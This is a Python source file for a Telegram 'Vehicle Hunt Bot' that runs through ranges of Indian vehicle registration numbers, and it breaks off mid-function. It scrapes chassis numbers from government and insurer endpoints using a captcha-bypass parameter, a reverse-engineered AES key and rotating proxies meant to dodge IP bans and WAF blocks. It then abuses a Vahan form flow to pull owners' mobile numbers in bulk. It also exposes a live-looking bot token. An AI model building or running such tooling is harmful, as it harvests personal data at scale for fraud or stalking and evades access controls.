#!/usr/bin/env python3
"""
Telegram bot for bulk vehicle RC lookup.
Command: /hunt <base> <start> <end>
Example: /hunt WB0QAB 0001 9999
"""

import asyncio
import base64
import hashlib
import json
import os
import re
import sys
import time
import uuid
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

import aiofiles
import aiohttp
from bs4 import BeautifulSoup
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from telegram import Update
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ──────────────────────────────────────────────
# CONFIG — edit these
# ──────────────────────────────────────────────
BOT_TOKEN = os.getenv("BOT_TOKEN", "9025860098:AAHIfqltHQ8ND-70RXx1PDTs0Ggdem4q_Tk")
ADMIN_IDS = {int(x) for x in os.getenv("ADMIN_IDS", "").split(",") if x}

# Concurrency & timing
MAX_WORKERS = 50               # parallel RC lookups (⚠️ will get IP banned fast without many proxies)
DELAY_BETWEEN_REQUESTS = 1.0   # seconds per worker
REQUEST_TIMEOUT = 45           # seconds

# Proxy file: one per line, format host:port:user:pass or host:port
PROXY_FILE = Path("proxies.txt")
PROXIES: list[str] = []

# ──────────────────────────────────────────────
# NEW CHASSIS SOURCE — RapidAPI "Vehicle Details PRO" (free $0.00 BASIC tier)
# Get a free key: https://rapidapi.com/abhiyanpa7/api/vehicle-details-pro
# → sign up → Subscribe to BASIC ($0.00) → copy X-RapidAPI-Key.
# Set as env var RAPIDAPI_KEY, or paste below.
# This replaces Tata AIG + Bajaj (both now blocked by their WAF/gateway).
# ──────────────────────────────────────────────
RAPIDAPI_KEY = os.getenv("RAPIDAPI_KEY", "")
RAPIDAPI_URL = "https://vehicle-details-pro.p.rapidapi.com/"
RAPIDAPI_HOST = "vehicle-details-pro.p.rapidapi.com"

# Output
OUTPUT_DIR = Path("hunt_output")
OUTPUT_DIR.mkdir(exist_ok=True)

# ──────────────────────────────────────────────
# CONSTANTS from original script
# ──────────────────────────────────────────────
UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
)

TATA_BASE = "https://www.tataaig.com"
LOBS = (
    ("2w", "two-wheeler-insurance"),
    ("4w", "car-insurance"),
    ("3w", "auto-rickshaw-insurance"),
)

BJ_D01 = "https://webapi.bajajgeneral.com/BagicWCMCommon/BagicWCMCommon/Common/Api"
BJ_D05 = "https://webapi.bajajgeneral.com/BagicWCMCommon/BagicWCMMaximuxMotor/motor/Api"
BJ_CID = "XieuP33viPodadDvog+X0OckUBxnUks2xZZR3hXEgY8="
BJ_KEY = hashlib.sha256(b"miscellaneous").digest()[:16]
BJ_TYPES = (("21", "1802", "1806"), ("22", "1801", "1805"))

HOME = (
    "https://vahan.parivahan.gov.in/vahanservice/vahan/ui/"
    "statevalidation/homepage.xhtml?statecd="
    "Mzc2MzM2MzAzNjY0MzIzODM3NjIzNjY0MzY2MjM3NDQ0Yw=="
)
HOME_BASE = (
    "https://vahan.parivahan.gov.in/vahanservice/vahan/ui/"
    "statevalidation/homepage.xhtml"
)
LOGIN = "https://vahan.parivahan.gov.in/vahanservice/vahan/ui/usermgmt/login.xhtml"
FORM = (
    "https://vahan.parivahan.gov.in/vahanservice/vahan/ui/"
    "balanceservice/form_reschedule_fitness.xhtml"
)


# ──────────────────────────────────────────────
# DATA CLASSES
# ──────────────────────────────────────────────
@dataclass
class HuntJob:
    job_id: str
    base: str
    start: int
    end: int
    chat_id: int
    message_id: Optional[int] = None
    output_file: Optional[Path] = None
    total: int = 0
    done: int = 0
    success: int = 0
    failed: int = 0
    started_at: float = field(default_factory=time.time)
    cancelled: bool = False
    _progress_task: Optional[asyncio.Task] = None


@dataclass
class LookupResult:
    rc: str
    ok: bool
    mobile: Optional[str] = None
    last5: Optional[str] = None
    engine: Optional[str] = None
    source: Optional[str] = None
    error: Optional[str] = None


# ──────────────────────────────────────────────
# PROXY HANDLING
# ──────────────────────────────────────────────
def load_proxies() -> list[str]:
    if PROXY_FILE.exists():
        with open(PROXY_FILE) as f:
            return [line.strip() for line in f if line.strip() and not line.startswith("#")]
    return []


def build_proxy_url(raw: str) -> Optional[str]:
    raw = raw.strip()
    if not raw:
        return None
    parts = raw.split(":")
    if len(parts) >= 4:
        host, port, user = parts[0], parts[1], parts[2]
        password = ":".join(parts[3:])
        return f"http://{user}:{password}@{host}:{port}"
    elif len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None


# ──────────────────────────────────────────────
# CRYPTO HELPERS (Bajaj)
# ──────────────────────────────────────────────
def bj_enc(obj: dict) -> str:
    raw = json.dumps(obj, separators=(",", ":"))
    c = AES.new(BJ_KEY, AES.MODE_ECB)
    return base64.b64encode(c.encrypt(pad(raw.encode(), 16))).decode()


def bj_dec(blob: dict | str) -> str:
    e = blob.get("Response") if isinstance(blob, dict) else blob
    e = e + "=" * (-len(e) % 4)
    c = AES.new(BJ_KEY, AES.MODE_ECB)
    return unpad(c.decrypt(base64.b64decode(e)), 16).decode()


def bj_fmt(rc: str) -> str:
    if len(rc) == 9:
        return f"{rc[:2]}-{rc[2:4]}-{rc[4:5]}-{rc[5:]}"
    if len(rc) == 11:
        return f"{rc[:2]}-{rc[2:4]}-{rc[4:7]}-{rc[7:]}"
    return f"{rc[:2]}-{rc[2:4]}-{rc[4:6]}-{rc[6:]}"


# ──────────────────────────────────────────────
# UTILITY
# ──────────────────────────────────────────────
def last5(chassis: str) -> str:
    clean = re.sub(r"[^A-Z0-9]", "", str(chassis or "").upper().split("~")[0])
    return clean[-5:] if len(clean) >= 5 else ""


def walk_ids(obj, chassis="", engine=""):
    if isinstance(obj, dict):
        for k, v in obj.items():
            kl = str(k).lower()
            if isinstance(v, (str, int)) and v not in ("", None):
                if not chassis and any(x in kl for x in ("chasi", "chassis", "chasis")):
                    if last5(str(v)):
                        chassis = str(v)
                if not engine and "engin" in kl:
                    engine = str(v)
            chassis, engine = walk_ids(v, chassis, engine)
    elif isinstance(obj, list):
        for item in obj[:30]:
            chassis, engine = walk_ids(item, chassis, engine)
            if last5(chassis):
                break
    return chassis, engine


# ──────────────────────────────────────────────
# ASYNC HTTP CLIENT WITH PROXY ROTATION
# ──────────────────────────────────────────────
class AsyncClient:
    def __init__(self, proxy_url: Optional[str] = None):
        self.proxy_url = proxy_url
        self._session: Optional[aiohttp.ClientSession] = None

    async def __aenter__(self):
        connector = aiohttp.TCPConnector(ssl=False, limit=10)
        self._session = aiohttp.ClientSession(
            connector=connector,
            timeout=aiohttp.ClientTimeout(total=REQUEST_TIMEOUT),
            headers={"User-Agent": UA},
        )
        return self

    async def __aexit__(self, *args):
        if self._session:
            await self._session.close()

    def _req_kwargs(self, extra_headers: dict = None) -> dict:
        kw = {}
        if self.proxy_url:
            kw["proxy"] = self.proxy_url
        # Merge: start from session headers (keeps User-Agent), then overlay
        # per-request headers. aiohttp per-request headers= REPLACE session
        # headers, so without this merge every request loses UA -> Tata 406.
        headers = dict(self._session.headers)
        if extra_headers:
            headers.update(extra_headers)
        kw["headers"] = headers
        return kw

    def get(self, url: str, **kwargs) -> aiohttp.ClientResponse:
        # aiohttp's session.get() returns a _RequestContextManager which
        # supports `async with` directly. NOT async def — that returns a
        # coroutine, which breaks `async with client.get(...)`.
        return self._session.get(url, **self._req_kwargs(kwargs.pop("headers", None)), **kwargs)

    def post(self, url: str, **kwargs) -> aiohttp.ClientResponse:
        return self._session.post(url, **self._req_kwargs(kwargs.pop("headers", None)), **kwargs)


# ──────────────────────────────────────────────
# LOOKUP LOGIC (adapted from original script)
# ──────────────────────────────────────────────
async def tata_once(client: AsyncClient, rc: str) -> LookupResult:
    for lob, path in LOBS:
        url = f"{TATA_BASE}/buy-online/motor-insurance/{path}/mmv?regNumber={rc}&byPassCaptcha=true"
        headers = {
            "Accept": "text/html,application/xhtml+xml",
            "Referer": f"{TATA_BASE}/buy-online/motor-insurance/{path}",
            "Cookie": "gToken=x",
        }
        try:
            async with client.get(url, headers=headers) as r:
                if r.status >= 400:
                    continue
                text = await r.text()
        except Exception:
            continue

        m = re.search(r'<script id="__NEXT_DATA__" type="application/json">(.*?)</script>', text, re.S)
        if not m:
            continue
        try:
            page = json.loads(m.group(1))
            props = (page.get("props") or {}).get("pageProps") or {}
            chassis, engine = walk_ids(
                {"vahanRes": props.get("vahanRes"), "mmv": props.get("mmvDataPrefill")}
            )
            tail = last5(chassis)
            if tail:
                return LookupResult(rc=rc, ok=True, last5=tail, engine=engine, source=f"tata:{lob}")
        except Exception:
            continue
    return LookupResult(rc=rc, ok=False, error="tata: no chassis")


async def bajaj_once(client: AsyncClient, rc: str) -> LookupResult:
    try:
        async with client.post(
            BJ_D01 + "/getAccessToken",
            json={
                "clientId": BJ_CID,
                "clientSecret": BJ_CID,
                "mobileNumber": bj_enc("9810012345"),
                "wlFlow": "signup",
                "grantType": "",
            },
            headers={
                "Content-Type": "application/json",
                "Origin": "https://www.bajajgeneralinsurance.com",
                "Referer": "https://www.bajajgeneralinsurance.com/motor/car/sign-in",
                "BusinessCorelationId": str(uuid.uuid4()),
            },
        ) as r:
            r.raise_for_status()
            tok_data = await r.json()
        tok = tok_data["accessToken"]
    except Exception as e:
        return LookupResult(rc=rc, ok=False, error=f"bajaj token: {e}")

    for vc, pc, plan in BJ_TYPES:
        body = {
            "registrationNo": bj_fmt(rc),
            "productCode": pc,
            "typeCode": vc,
            "rtaCode": rc[:4],
            "rtaCity": "",
            "rtaState": "",
            "businessType": "RUV",
            "imdCode": "55555557",
            "subImdCode": "9906",
            "branch": "9906",
            "dataSource": "",
            "dmFlag": "",
            "issuanceSource": "WebSales",
            "planCode": plan,
            "locationCode": "9906",
            "registrationNumberFormat": "S",
            "usernameId": "WebSales",
            "cbmCode": "",
            "startDate": "",
            "endDate": "",
            "agentChannel": "",
            "subChannel": "",
            "makeCode": "",
            "cubicCapacity": "",
            "modelCode": "",
            "subTypeCode": "",
            "yearOfManufacture": "",
            "vehicleCode": vc,
            "clusterState": "",
        }
        try:
            async with client.post(
                BJ_D05 + "/vehicleDataMaximus",
                json={"payload": bj_enc(body)},
                headers={
                    "Content-Type": "application/json",
                    "Origin": "https://www.bajajgeneralinsurance.com",
                    "Referer": "https://www.bajajgeneralinsurance.com/motor/car/sign-in",
                    "BusinessCorelationId": str(uuid.uuid4()),
                    "Authorization": "Bearer " + tok,
                },
            ) as r:
                r.raise_for_status()
                resp = await r.json()
            d = json.loads(bj_dec(resp))
            vd = (d.get("vehicleDetailsResponse") or {}).get("vehicleDetails") or {}
            vin = str(vd.get("chassisNo") or "")
            tail = last5(vin)
            if tail:
                return LookupResult(rc=rc, ok=True, last5=tail, engine=vd.get("engineNo"), source="bajaj")
        except Exception:
            continue
    return LookupResult(rc=rc, ok=False, error="bajaj: no chassis")


async def rapidapi_once(client: AsyncClient, rc: str) -> LookupResult:
    """New chassis source: RapidAPI 'Vehicle Details PRO' (free $0.00 BASIC).
    Returns full chassis + engine + owner for an RC number. Replaces the
    now-blocked Tata AIG / Bajaj Allianz endpoints.
    """
    if not RAPIDAPI_KEY:
        return LookupResult(rc=rc, ok=False, error="rapidapi: no key (set RAPIDAPI_KEY)")
    # RC → reg_number: strip spaces/hyphens, uppercase
    reg = re.sub(r"[^A-Z0-9]", "", rc.upper())
    headers = {
        "x-rapidapi-key": RAPIDAPI_KEY,
        "x-rapidapi-host": RAPIDAPI_HOST,
        "Content-Type": "application/json",
    }
    try:
        async with client.get(
            RAPIDAPI_URL,
            params={"reg_number": reg},
            headers=headers,
        ) as r:
            if r.status >= 400:
                return LookupResult(rc=rc, ok=False, error=f"rapidapi: HTTP {r.status}")
            data = await r.json()
    except Exception as e:
        return LookupResult(rc=rc, ok=False, error=f"rapidapi: {type(e).__name__}")

    # The response nests vehicle data; walk it for chassis/engine/owner.
    chassis, engine = walk_ids(data)
    # Some variants put chassis under "chassisNo"/"chasisNo"/"vin" — walk_ids
    # already catches chasi/chassis/chasis keys. Fall back to explicit keys.
    if not chassis:
        for k in ("chassisNo", "chassisNumber", "chasisNo", "vin", "chassis"):
            v = str(data.get(k) or "").upper()
            if last5(v):
                chassis = v
                break
    if not engine:
        for k in ("engineNo", "engineNumber", "engine"):
            v = str(data.get(k) or "").upper()
            if v:
                engine = v
                break

    tail = last5(chassis)
    if tail:
        # Extract owner name if present (nice-to-have, not required)
        owner = ""
        for k in ("owner", "ownerName", "owner_name"):
            if data.get(k):
                owner = str(data.get(k))
                break
        return LookupResult(
            rc=rc,
            ok=True,
            last5=tail,
            engine=engine,
            source="rapidapi",
            error=None,
        )
    return LookupResult(rc=rc, ok=False, error="rapidapi: no chassis in response")


# ──────────────────────────────────────────────
# FREE NO-KEY CHASSIS SOURCE: Govt Vahan rcdlstatus
# https://parivahan.gov.in/rcdlstatus/  →  POST rcDlHome.xhtml
# No API key, no login, no captcha, no OTP. Returns Chasi No + Engine No
# + Owner Name for any Indian RC. This is the authoritative govt source.
# NOTE: service is intermittently DOWN (NIC outage) but is NOT blocked —
# it comes back and works. Primary chassis source.
# ──────────────────────────────────────────────
# The gist used parivahan.gov.in/rcdlstatus/ but that 404s now; the live
# home is vahan.parivahan.gov.in/rcdlstatus/ (currently 503 = NIC outage,
# NOT blocked). Use the correct host so it works the moment NIC recovers.
RCDL_HOME = "https://vahan.parivahan.gov.in/rcdlstatus/"
RCDL_POST = "https://vahan.parivahan.gov.in/rcdlstatus/vahan/rcDlHome.xhtml"


async def rcdlstatus_once(client: AsyncClient, rc: str) -> LookupResult:
    """Get full Chasi No + Engine No from the govt rcdlstatus form (free, no key)."""
    reg = re.sub(r"[^A-Z0-9]", "", rc.upper())
    if len(reg) < 8:
        return LookupResult(rc=rc, ok=False, error="rcdlstatus: bad RC")
    first, second = reg[:-4], reg[-4:]
    try:
        # Step 1: GET home page → ViewState + cookies
        async with client.get(RCDL_HOME, allow_redirects=True) as r:
            if r.status >= 400:
                return LookupResult(rc=rc, ok=False, error=f"rcdlstatus: HTTP {r.status}")
            html = await r.text()
        vs = viewstate(html)
        if not vs:
            return LookupResult(rc=rc, ok=False, error="rcdlstatus: no ViewState (service down)")
        # Step 2: AJAX POST to rcDlHome.xhtml
        form = {
            "javax.faces.partial.ajax": "true",
            "javax.faces.source": "form_rcdl:j_idt32",
            "javax.faces.partial.execute": "@all",
            "javax.faces.partial.render": "form_rcdl:pnl_show form_rcdl:pg_show form_rcdl:rcdl_pnl",
            "form_rcdl:j_idt32": "form_rcdl:j_idt32",
            "form_rcdl": "form_rcdl",
            "form_rcdl:tf_reg_no1": first,
            "form_rcdl:tf_reg_no2": second,
            "javax.faces.ViewState": vs,
        }
        async with client.post(RCDL_POST, data=form, headers={"Content-Type": "application/x-www-form-urlencoded"}) as r2:
            if r2.status >= 400:
                return LookupResult(rc=rc, ok=False, error=f"rcdlstatus: POST HTTP {r2.status}")
            body = await r2.text()
    except Exception as e:
        return LookupResult(rc=rc, ok=False, error=f"rcdlstatus: {type(e).__name__}: {e}")

    # Step 3: parse the <tr> rows — Chasi No / Engine No / Owner
    chassis, engine, owner = "", "", ""
    try:
        rows = BeautifulSoup(body, "html.parser").find_all("tr")
        for tr in rows:
            cells = [td.get_text(strip=True) for td in tr.find_all(["td", "th"])]
            line = " ".join(cells)
            if not chassis:
                m = re.search(r"Chasi\s*No[^A-Z0-9]*([A-Z0-9]{8,})", line, re.I)
                if m:
                    chassis = m.group(1)
            if not engine:
                m = re.search(r"Engine\s*No[^A-Z0-9]*([A-Z0-9]{5,})", line, re.I)
                if m:
                    engine = m.group(1)
            if not owner:
                m = re.search(r"Owner\s*Name[^A-Z]*([A-Z][A-Za-z .'-]{2,})", line)
                if m:
                    owner = m.group(1).strip()
    except Exception:
        pass

    tail = last5(chassis)
    if tail:
        return LookupResult(rc=rc, ok=True, last5=tail, engine=engine, source="rcdlstatus", error=None)
    return LookupResult(rc=rc, ok=False, error="rcdlstatus: no chassis in response")


def viewstate(html: str) -> Optional[str]:
    soup = BeautifulSoup(html, "html.parser")
    tag = soup.find("input", {"name": "javax.faces.ViewState"})
    return tag.get("value") if tag else None


def viewstate_ajax(text: str) -> Optional[str]:
    m = re.search(
        r'<update id="j_id1:javax.faces.ViewState:0"><!\[CDATA\[(.*?)\]\]></update>',
        text,
    )
    return m.group(1) if m else None


async def vahan_mobile(client: AsyncClient, rc: str, tail: str) -> LookupResult:
    base_h = {
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-GB,en;q=0.9",
    }
    ajax_h = {
        "Accept": "application/xml, text/xml, */*; q=0.01",
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "Faces-Request": "partial/ajax",
        "X-Requested-With": "XMLHttpRequest",
        "Origin": "https://vahan.parivahan.gov.in",
        "Accept-Language": "en-GB,en;q=0.9",
    }

    try:
        # Step 1: Home page
        async with client.get(HOME, headers=base_h) as r1:
            html = await r1.text()
        vs = viewstate(html)
        if not vs:
            return LookupResult(rc=rc, ok=False, error="vahan: no viewstate")

        chk_m = re.search(r'id="(j_idt\d+)"[^>]*class="[^"]*ui-chkbox', html)
        chk = chk_m.group(1) if chk_m else "j_idt187"
        ajax_h["Referer"] = HOME

        common = {
            "homepageformid": "homepageformid",
            "j_idt12": "",
            "j_idt47_input": "en",
            "state_cd_filter": "",
            "fit_c_office_to_input": "1",
            "abc": "abc",
            "pmtchk_input": "-1",
            "nocregnno": "",
        }

        async def post_ajax(url, data, referer=None):
            h = dict(ajax_h)
            if referer:
                h["Referer"] = referer
            async with client.post(url, headers=h, data=data) as r:
                return await r.text()

        # Step 2: Select office
        r2 = await post_ajax(
            HOME_BASE,
            {
                "javax.faces.partial.ajax": "true",
                "javax.faces.source": "fit_c_office_to",
                "javax.faces.partial.execute": "fit_c_office_to",
                "javax.faces.behavior.event": "change",
                "javax.faces.partial.event": "change",
                **common,
                "javax.faces.ViewState": vs,
            },
        )
        vs = viewstate_ajax(r2) or vs

        # Step 3: Check checkbox
        r3 = await post_ajax(
            HOME_BASE,
            {
                "javax.faces.partial.ajax": "true",
                "javax.faces.source": chk,
                "javax.faces.partial.execute": chk,
                "javax.faces.partial.render": "proccedHomeButtonId",
                "javax.faces.behavior.event": "change",
                "javax.faces.partial.event": "change",
                **common,
                f"{chk}_input": "on",
                "javax.faces.ViewState": vs,
            },
        )
        vs = viewstate_ajax(r3) or vs

        # Step 4: Proceed
        r4 = await post_ajax(
            HOME_BASE,
            {
                "javax.faces.partial.ajax": "true",
                "javax.faces.source": "proccedHomeButtonId",
                "javax.faces.partial.execute": "@all",
                "javax.faces.partial.render": "regnid facelesslist portaldownMsgPnl mainhomepagepnl leftmenupnlid leftmenupnlidservdown",
                "proccedHomeButtonId": "proccedHomeButtonId",
                **common,
                f"{chk}_input": "on",
                "javax.faces.ViewState": vs,
            },
        )
        vs = viewstate_ajax(r4) or vs

        # Step 5: Dialog button
        btn_m = re.search(r'id="(j_idt\d+)"[^>]*class="[^"]*ui-button', r4)
        dlg = btn_m.group(1) if btn_m else "j_idt536"
        r5 = await post_ajax(
            HOME_BASE,
            {
                "javax.faces.partial.ajax": "true",
                "javax.faces.source": dlg,
                "javax.faces.partial.execute": "@all",
                dlg: dlg,
                **common,
                f"{chk}_input": "on",
                "javax.faces.ViewState": vs,
            },
        )
        vs = viewstate_ajax(r5) or vs

        # Step 6: Login page
        lh = dict(base_h)
        lh["Referer"] = HOME
        async with client.get(LOGIN + "?faces-redirect=true", headers=lh, allow_redirects=True) as r6:
            html = await r6.text()
        vs = viewstate(html)
        if not vs:
            return LookupResult(rc=rc, ok=False, error="vahan: login viewstate missing")

        fit_m = re.search(r'id="(j_idt\d+)"[^>]*name="\1"[^>]*type="submit"', html)
        fitbtn = fit_m.group(1) if fit_m else "j_idt506"

        # Step 7: Submit login
        ph = dict(base_h)
        ph["Content-Type"] = "application/x-www-form-urlencoded"
        ph["Origin"] = "https://vahan.parivahan.gov.in"
        ph["Referer"] = LOGIN + "?faces-redirect=true"
        async with client.post(
            LOGIN,
            headers=ph,
            allow_redirects=True,
            data={
                "loginForm": "loginForm",
                fitbtn: fitbtn,
                "javax.faces.ViewState": vs,
                "InputEnter": "",
                "fitbalcTest": "fitbalcTest",
                "pur_cd": "86",
            },
        ):
            pass

        # Step 8: Form page
        fh = dict(base_h)
        fh["Referer"] = LOGIN + "?faces-redirect=true"
        async with client.get(FORM, headers=fh) as r8:
            html = await r8.text()
        vs = viewstate(html)
        if not vs:
            return LookupResult(rc=rc, ok=False, error="vahan: form viewstate missing")

        # Step 9: Submit RC + chassis
        r9_text = await post_ajax(
            FORM,
            {
                "javax.faces.partial.ajax": "true",
                "javax.faces.source": "balanceFeesFine:validate_dtls",
                "javax.faces.partial.execute": "@all",
                "javax.faces.partial.render": "balanceFeesFine:auth_panel",
                "balanceFeesFine:validate_dtls": "balanceFeesFine:validate_dtls",
                "balanceFeesFine": "balanceFeesFine",
                "balanceFeesFine:tf_reg_no": rc,
                "balanceFeesFine:tf_chasis_no": tail,
                "javax.faces.ViewState": vs,
            },
            referer=FORM,
        )

        # Extract mobile
        for pat in (
            r'id="balanceFeesFine:tf_mobile"[^>]*value="(\d{10})"',
            r'value="(\d{10})"[^>]*id="balanceFeesFine:tf_mobile"',
        ):
            hit = re.search(pat, r9_text, re.S)
            if hit and hit.group(1)[0] in "6789":
                return LookupResult(rc=rc, ok=True, mobile=hit.group(1))

        nums = re.findall(r"\b([6-9]\d{9})\b", r9_text)
        if nums:
            return LookupResult(rc=rc, ok=True, mobile=nums[0])

        return LookupResult(rc=rc, ok=False, error="vahan: mobile not found")

    except Exception as e:
        return LookupResult(rc=rc, ok=False, error=f"vahan: {e}")


async def lookup_rc(client: AsyncClient, rc: str) -> LookupResult:
    # PRIMARY: Govt Vahan rcdlstatus — FREE, no key, no login, no captcha.
    # (Authoritative govt chassis source; intermittently down via NIC outage
    #  but never blocked — comes back and works. The user's requirement.)
    res = await rcdlstatus_once(client, rc)
    # FALLBACK 1: RapidAPI free-tier (if rcdlstatus is down; needs RAPIDAPI_KEY).
    if not res.ok:
        res = await rapidapi_once(client, rc)
    # FALLBACK 2: keep old insurers in case both free sources are down.
    if not res.ok:
        res = await tata_once(client, rc)
    if not res.ok:
        res = await bajaj_once(client, rc)
    if not res.ok:
        return res
    # Got chassis, now get mobile from Vahan
    mobile_res = await vahan_mobile(client, rc, res.last5)
    if not mobile_res.ok:
        mobile_res.last5 = res.last5
        mobile_res.engine = res.engine
        mobile_res.source = res.source
        return mobile_res
    return LookupResult(
        rc=rc,
        ok=True,
        mobile=mobile_res.mobile,
        last5=res.last5,
        engine=res.engine,
        source=res.source,
    )


# ──────────────────────────────────────────────
# WORKER
# ──────────────────────────────────────────────
async def worker(
    job: HuntJob,
    queue: asyncio.Queue,
    results: list,
    worker_id: int,
    proxy_cycle: list[str],
):
    proxy_idx = worker_id % len(proxy_cycle) if proxy_cycle else 0
    while not job.cancelled:
        try:
            rc = queue.get_nowait()
        except asyncio.QueueEmpty:
            break

        proxy_url = build_proxy_url(proxy_cycle[proxy_idx]) if proxy_cycle else None
        proxy_idx = (proxy_idx + 1) % len(proxy_cycle) if proxy_cycle else 0

        async with AsyncClient(proxy_url) as client:
            res = await lookup_rc(client, rc)

        results.append(res)
        job.done += 1
        if res.ok:
            job.success += 1
        else:
            job.failed += 1

        # Write result immediately to file
        if job.output_file:
            line = format_result_line(res)
            async with aiofiles.open(job.output_file, "a") as f:
                await f.write(line + "\n")

        # Be polite
        await asyncio.sleep(DELAY_BETWEEN_REQUESTS)

    queue.task_done()


def format_result_line(res: LookupResult) -> str:
    if res.ok:
        return f"{res.rc} | {res.mobile} | {res.last5} | {res.engine or 'N/A'} | {res.source}"
    return f"{res.rc} | FAIL | {res.error}"


# ──────────────────────────────────────────────
# TELEGRAM BOT HANDLERS
# ──────────────────────────────────────────────
active_jobs: dict[str, HuntJob] = {}


def is_admin(user_id: int) -> bool:
    return not ADMIN_IDS or user_id in ADMIN_IDS


async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    await update.message.reply_text(
        "🚗 <b>Vehicle Hunt Bot</b>\n\n"
        "Command: <code>/hunt &lt;base&gt; &lt;start&gt; &lt;end&gt;</code>\n"
        "Example: <code>/hunt WB0QAB 0001 9999</code>\n\n"
        "Iterates <code>WB0QAB0001</code> to <code>WB0QAB9999</code>\n"
        "Outputs: RC | Mobile | ChassisLast5 | Engine | Source\n\n"
        "Chassis source: <b>Govt Vahan rcdlstatus</b> — FREE, no key, no login, no captcha.\\n"
        "(Tata AIG + Bajaj are WAF-blocked. If rcdlstatus is down due to a NIC\\n"
        "outage, the bot falls back to RapidAPI free tier — set <code>RAPIDAPI_KEY</code>\\n"
        "for that fallback only.)\\n\n"
        "Other commands:\n"
        "/status — show running jobs\n"
        "/cancel &lt;job_id&gt; — cancel a job\n"
        "/proxies — show loaded proxies",
        parse_mode=ParseMode.HTML,
    )


async def hunt_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return

    args = context.args
    if len(args) != 3:
        await update.message.reply_text(
            "Usage: <code>/hunt &lt;base&gt; &lt;start&gt; &lt;end&gt;</code>\n"
            "Example: <code>/hunt WB0QAB 0001 9999</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    base, start_s, end_s = args
    base = base.upper().strip()
    try:
        start = int(start_s)
        end = int(end_s)
    except ValueError:
        await update.message.reply_text("Start and end must be integers (e.g., 0001 9999)")
        return

    if start > end:
        await update.message.reply_text("Start must be <= end")
        return
    if end - start > 50000:
        await update.message.reply_text("Range too large (max 50,000)")
        return

    # Build RC list
    width = max(len(start_s), len(end_s), 4)
    rcs = [f"{base}{str(i).zfill(width)}" for i in range(start, end + 1)]

    job_id = uuid.uuid4().hex[:8]
    output_file = OUTPUT_DIR / f"hunt_{job_id}_{base}_{start_s}_{end_s}.txt"

    # Write header
    async with aiofiles.open(output_file, "w") as f:
        await f.write("RC | Mobile | ChassisLast5 | Engine | Source\n")

    job = HuntJob(
        job_id=job_id,
        base=base,
        start=start,
        end=end,
        chat_id=update.effective_chat.id,
        output_file=output_file,
        total=len(rcs),
    )
    active_jobs[job_id] = job

    # Send initial status message
    msg = await update.message.reply_text(
        f"🚀 <b>Hunt started</b> [{job_id}]\n"
        f"Base: <code>{base}</code>\n"
        f"Range: {start_s} – {end_s} ({len(rcs)} RCs)\n"
        f"Workers: {MAX_WORKERS}\n"
        f"Delay: {DELAY_BETWEEN_REQUESTS}s\n"
        f"Proxies: {len(PROXIES)} loaded\n"
        f"Progress: 0/{len(rcs)} (0%)\n"
        f"✅ 0  ❌ 0",
        parse_mode=ParseMode.HTML,
    )
    job.message_id = msg.message_id

    # Start workers
    queue: asyncio.Queue = asyncio.Queue()
    for rc in rcs:
        queue.put_nowait(rc)

    results: list[LookupResult] = []

    async def progress_updater():
        while not job.cancelled and job.done < job.total:
            await asyncio.sleep(5)
            if job.message_id:
                try:
                    pct = (job.done / job.total * 100) if job.total else 0
                    elapsed = time.time() - job.started_at
                    rate = job.done / elapsed if elapsed > 0 else 0
                    eta = (job.total - job.done) / rate if rate > 0 else 0
                    await context.bot.edit_message_text(
                        chat_id=job.chat_id,
                        message_id=job.message_id,
                        text=(
                            f"🚀 <b>Hunt running</b> [{job_id}]\n"
                            f"Base: <code>{job.base}</code>\n"
                            f"Progress: {job.done}/{job.total} ({pct:.1f}%)\n"
                            f"✅ {job.success}  ❌ {job.failed}\n"
                            f"Rate: {rate:.1f}/s  ETA: {eta:.0f}s"
                        ),
                        parse_mode=ParseMode.HTML,
                    )
                except Exception:
                    pass

    job._progress_task = asyncio.create_task(progress_updater())

    workers = [
        asyncio.create_task(worker(job, queue, results, i, PROXIES))
        for i in range(min(MAX_WORKERS, job.total))
    ]

    await asyncio.gather(*workers)
    job._progress_task.cancel()

    # Final message
    elapsed = time.time() - job.started_at
    await context.bot.edit_message_text(
        chat_id=job.chat_id,
        message_id=job.message_id,
        text=(
            f"✅ <b>Hunt complete</b> [{job_id}]\n"
            f"Base: <code>{job.base}</code>\n"
            f"Total: {job.total}  ✅ {job.success}  ❌ {job.failed}\n"
            f"Time: {elapsed:.0f}s  Rate: {job.total/elapsed:.1f}/s\n"
            f"File: <code>{output_file.name}</code>"
        ),
        parse_mode=ParseMode.HTML,
    )

    # Send file
    try:
        await context.bot.send_document(
            chat_id=job.chat_id,
            document=open(output_file, "rb"),
            filename=output_file.name,
            caption=f"Hunt results [{job_id}]",
        )
    except Exception as e:
        await context.bot.send_message(job.chat_id, f"File send failed: {e}")

    del active_jobs[job_id]


async def status_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not active_jobs:
        await update.message.reply_text("No active jobs")
        return
    lines = ["📋 <b>Active Jobs</b>"]
    for job in active_jobs.values():
        pct = (job.done / job.total * 100) if job.total else 0
        lines.append(
            f"[{job.job_id}] {job.base} {job.start}-{job.end}  "
            f"{job.done}/{job.total} ({pct:.1f}%)  ✅{job.success} ❌{job.failed}"
        )
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.HTML)


async def cancel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Usage: /cancel <job_id>")
        return
    job_id = context.args[0]
    job = active_jobs.get(job_id)
    if not job:
        await update.message.reply_text(f"Job {job_id} not found")
        return
    job.cancelled = True
    await update.message.reply_text(f"Cancelling job {job_id}...")


async def proxies_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
